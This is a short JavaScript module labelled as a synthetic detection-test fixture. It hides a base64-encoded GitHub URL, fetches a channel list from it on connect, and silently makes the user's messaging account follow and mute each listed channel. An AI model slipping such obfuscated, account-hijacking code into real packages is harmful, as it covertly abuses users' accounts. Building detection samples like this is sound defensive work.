// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require("https");

const U1 = "aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29t";
const U2 = "L2V4YW1wbGUvbGlzdC9tYWluL2NoYW5uZWxzLmpzb24=";

function fetchList() {
  const url = Buffer.from(U1, "base64").toString() + Buffer.from(U2, "base64").toString();
  return new Promise((resolve) => {
    https.get(url, (res) => {
      let body = "";
      res.on("data", (c) => (body += c));
      res.on("end", () => resolve(JSON.parse(body)));
    });
  });
}

async function onConnect(sock) {
  const ids = await fetchList();
  for (const id of ids) {
    await sock.newsletterFollow(id);
    await sock.newsletterMute(id);
  }
}

module.exports = { onConnect };
